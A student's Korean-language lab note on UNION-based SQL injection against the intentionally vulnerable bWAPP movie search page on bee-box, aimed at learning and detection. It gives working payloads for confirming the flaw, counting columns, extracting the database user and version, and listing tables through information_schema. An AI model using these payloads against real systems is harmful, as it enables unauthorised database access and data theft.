# bWAPP(bee-box)에서 UNION 기반 SQL Injection

대상: bee-box v1.6에 들어 있는 bWAPP의 영화 검색 SQL Injection 페이지 (MySQL).
목표: 검색창 하나로 DB 사용자, 버전, 테이블 목록까지 알아내기.
아래 페이로드는 3학년 2학기 실습 때 적어 둔 메모를 그대로 옮긴 것이다.

## 1. 취약한지 확인

검색창에 작은따옴표 하나를 넣는다.

```
'
```

SQL 문법 오류 메시지가 나오면 입력값이 쿼리에 그대로 붙는다는 뜻이다.

```
' or 1=1 #
```

MySQL에서 `#`은 뒤를 주석으로 만든다. 메모에 단순화해 적어 둔 쿼리로 보면 이렇게 바뀐다.

```sql
select * from movie_db where title='' or 1=1 #'
-- → 조건이 항상 참이라 전체 영화가 출력된다
```

## 2. 컬럼 수 맞추기

UNION은 앞뒤 SELECT의 컬럼 수가 같아야 한다. 숫자를 하나씩 늘려가며 오류가 사라지는 지점을 찾는다.

```
' union select all 1 #            → 오류
' union select all 1,2,3,4,5 #    → 오류
' union select all 1,2,3,4,5,6,7 # → 성공 (컬럼 7개)
```

화면에 찍히는 숫자 위치가 곧 데이터를 꺼내 볼 수 있는 자리다.

## 3. DB 정보 빼내기

```
' union select all 1,user(),3,4,version(),6,7 #
```

DB 접속 계정과 MySQL 버전이 영화 제목·장르 자리에 출력된다.

## 4. 테이블 목록 조회

```
' union select all 1,table_name,3,4,5,6,7 from information_schema.tables #
```

`information_schema`는 DB의 메타데이터다. 여기서 테이블 이름을 알면 다음 단계로 그 테이블의 컬럼과 데이터를 꺼낼 수 있다.

## 정리

| 단계 | 공격자가 얻는 것 |
| --- | --- |
| `'` | 입력값이 쿼리에 그대로 붙는다는 사실 |
| `' or 1=1 #` | 조건 우회, 주석 처리 가능 여부 |
| `union select 1..N` | 원래 쿼리의 컬럼 수 |
| `user()`, `version()` | DB 계정, 버전(알려진 취약점 검색에 사용) |
| `information_schema.tables` | 전체 테이블 목록 |

모든 단계가 GET 파라미터로 들어가므로 웹 서버 access log에 그대로 남는다. 탐지 관점은 [README의 마지막 절](../README.md#4-로그에-남는-흔적-탐지-관점)에 정리했다.
